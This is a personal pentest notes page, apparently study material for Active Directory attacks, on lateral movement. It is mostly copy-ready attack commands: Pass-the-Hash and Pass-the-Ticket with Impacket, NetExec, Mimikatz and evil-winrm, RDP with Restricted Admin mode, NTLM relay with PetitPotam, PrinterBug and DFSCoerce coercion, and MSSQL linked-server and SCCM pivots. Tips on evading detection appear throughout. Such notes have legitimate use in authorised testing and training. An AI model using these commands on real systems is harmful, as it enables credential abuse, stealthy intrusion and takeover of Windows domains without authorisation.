# 🚶‍♂️➡️🚶‍♀️Pivoting
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

## 🌉 Lateral Movement Techniques

> [!TLDR] Mission Control
> You have credentials (hash, ticket, or password) on one host. Now move to another. The method you pick depends on **what you have** (hash vs. ticket), **what's open** (SMB, WinRM, RDP), and **how loud you can afford to be**.

---

> [!CHECK] **Pass-the-Hash (PtH)**
> - [ ] Authenticate and execute remotely using **only an NTLM hash** — no plaintext password required.
> 
> > [!WARNING] Detection & Stealth Trade-offs
> > - `psexec.py` / `smbexec.py` → install a temporary service → **noisy** (triggers Event ID 7045).
> > - `wmiexec.py` → uses WMI, **no service install** → stealthier, but leaves SMB + TMP file artifacts.
> > - `nxc` / `evil-winrm` → modern, consolidated go-tos.
> 
> > [!EXAMPLE] Bash (Linux / Kali)
> > ```bash
> > nxc smb 10.10.10.20 -u Admin -H 2b576acbe6bcfda7294d6bd18041b8fe -x "whoami"          # NetExec: execute command remotely using NTLM hash
> > wmiexec.py corp.local/Admin@10.10.10.20 -hashes :2b576acbe6bcfda7294d6bd18041b8fe       # Impacket: execute via WMI (no service install — stealthiest)
> > smbexec.py corp.local/Admin@10.10.10.20 -hashes :2b576acbe6bcfda7294d6bd18041b8fe       # Impacket: execute via SMB service install (noisier)
> > ```
> 
> > [!SUCCESS] Over-Pass-the-Hash (OPtH)
> > Mimikatz `sekurlsa::pth` doesn't just *pass* the hash — it requests **fresh Kerberos tickets (TGT)** from the KDC using that hash. This gives you full Kerberos auth, which is essential when NTLM is blocked.
> > ```powershell
> > sekurlsa::pth /user:Admin /domain:corp.local /ntlm:2b576acbe6bcfda7294d6bd18041b8fe /run:"cmd.exe"
> > ```

---

> [!CHECK] **Pass-the-Ticket (PtT)**
> - [ ] Reuse a **stolen Kerberos ticket** to authenticate without knowing the password or hash.
> 
> > [!ATTENTION] Ticket Formats
> > - `.kirbi` = a single exported ticket (Windows / Mimikatz) → inject with `kerberos::ptt`.
> > - `.ccache` = a credential cache (Linux) → use via `export KRB5CCNAME=...` then Impacket's `-k -no-pass`.
> 
> > [!EXAMPLE] Mimikatz (Windows)
> > ```powershell
> > kerberos::ptt C:\temp\ticket.kirbi           # Inject a stolen .kirbi ticket into the current session
> > ```
> 
> > [!EXAMPLE] Impacket (Linux)
> > ```bash
> > export KRB5CCNAME=/tmp/ticket.ccache         # Point the environment at the ccache
> > psexec.py -k -no-pass corp.local/Admin@10.10.10.20 # Use Kerberos auth (via KRB5CCNAME) instead of password/hash
> > ```

---

> [!CHECK] **RDP Lateral Movement**
> - [ ] Spawn a full **interactive desktop**; hash-based RDP requires Restricted Admin Mode.
> 
> > [!DANGER] Prerequisite: Restricted Admin Mode (RAM)
> > - Pass-the-Hash RDP **only works if Restricted Admin Mode is enabled on the target**.
> > - **Counterintuitive registry value:** set `DisableRestrictedAdmin` = `0` to **enable** it (0 = "do *not* disable").
> > - RAM sends the **hash/ticket**, never the plaintext password, over the wire.
> 
> > [!EXAMPLE] Linux (xfreerdp)
> > ```bash
> > xfreerdp /v:10.10.10.20 /u:corp\Admin /pth:2b576acbe6bcfda7294d6bd18041b8fe /dynamic-resolution # RDP using PtH (requires RAM enabled on target)
> > ```
> 
> > [!EXAMPLE] Windows (mstsc + enable RAM)
> > ```cmd
> > mstsc.exe /v:10.10.10.20 /restrictedadmin    # Initiate Restricted Admin RDP (uses hash/ticket, not plaintext)
> > reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD /f  # Enable RAM remotely (needs admin)
> > ```

---

> [!CHECK] **WinRM / PowerShell Remoting**
> - [ ] Use **port 5985/5986** for a clean, scriptable remote shell.
> 
> > [!SUCCESS] Pro Tip
> > `evil-winrm` gives you a stable, interactive prompt with built-in **upload/download** — far nicer than raw `Invoke-Command` for sustained C2-style access.
> 
> > [!EXAMPLE] Bash (evil-winrm / nxc)
> > ```bash
> > evil-winrm -i 10.10.10.20 -u Admin -H 2b576acbe6bcfda7294d6bd18041b8fe          # Ruby: interactive WinRM shell using PtH
> > nxc winrm 10.10.10.20 -u Admin -H 2b576acbe6bcfda7294d6bd18041b8fe -x "whoami"  # NetExec: execute command via WinRM using hash
> > ```
> 
> > [!EXAMPLE] PowerShell (native)
> > ```powershell
> > Invoke-Command -ComputerName 10.10.10.20 -ScriptBlock {whoami} -Credential $cred  # Native remote execution
> > ```

---

> [!CHECK] **NTLM Relay & Coercion**
> - [ ] **Force** a target (often a DC) to authenticate to you, then **relay** that auth to a service that grants privilege escalation.
> 
> > [!DANGER] THE Prerequisite: SMB Signing
> > - Relaying SMB auth **only works if SMB Signing is DISABLED** on the target.
> > - On modern/patched domains, SMB signing is usually **on for DCs** → pivot to relaying to **AD CS (ESC8)** or **LDAP** instead, or target non-DC hosts.
> 
> > [!ATTENTION] Coercion Templates
> > - **PetitPotam** (MS-EFSRPC), **PrinterBug** (MS-RPRN), **DFSCoerce** (MS-DFSNM) — all *force* a DC to authenticate to your listener.
> > - Combine coercion + `ntlmrelayx` → relay to **LDAP** to create a new Domain Admin, or to **AD CS (ESC8)** to request a DC certificate.
> 
> > [!EXAMPLE] Bash
> > ```bash
> > sudo ntlmrelayx.py -tf targets.txt -smb2support -i   # Start relay listener (targets.txt = IPs with SMB signing disabled)
> > PetitPotam.py 10.10.10.5 10.10.10.10                 # Coerce DC (.10) to auth to our listener (.5) via MS-EFSRPC
> > PrinterBug.py 10.10.10.10 10.10.10.5                 # Coerce DC to auth via Print Spooler (MS-RPRN)
> > DFSCoerce.py 10.10.10.10 10.10.10.5                 # Coerce DC to auth via Distributed File System (MS-DFSNM)
> > # Pair any coercion above with ntlmrelayx → relay to LDAP (add DA) or AD CS (ESC8).
> > ```

---

> [!CHECK] **MSSQL & SCCM Lateral Movement**
> - [ ] Abuse **trusted database links** or **SCCM's SYSTEM-level deployment** to pivot.
> 
> > [!ATTENTION] Why These Matter
> > - MSSQL **linked servers** let you hop to a second DB (often the DC or a higher-privileged host) and run `xp_cmdshell` *there*.
> > - SCCM **client push** runs your payload as **SYSTEM** on the target → instant SYSTEM-level foothold.
> 
> > [!EXAMPLE] SQL (T-SQL)
> > ```sql
> > EXECUTE('xp_cmdshell "whoami"') AT "LinkedServer";  -- Execute command on a linked MSSQL server
> > ```
> 
> > [!EXAMPLE] Bash (SharpSCCM)
> > ```bash
> > SharpSCCM.exe invoke client-push -t 10.10.10.20     # Trigger SCCM client push to run payload on target as SYSTEM
> > ```

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

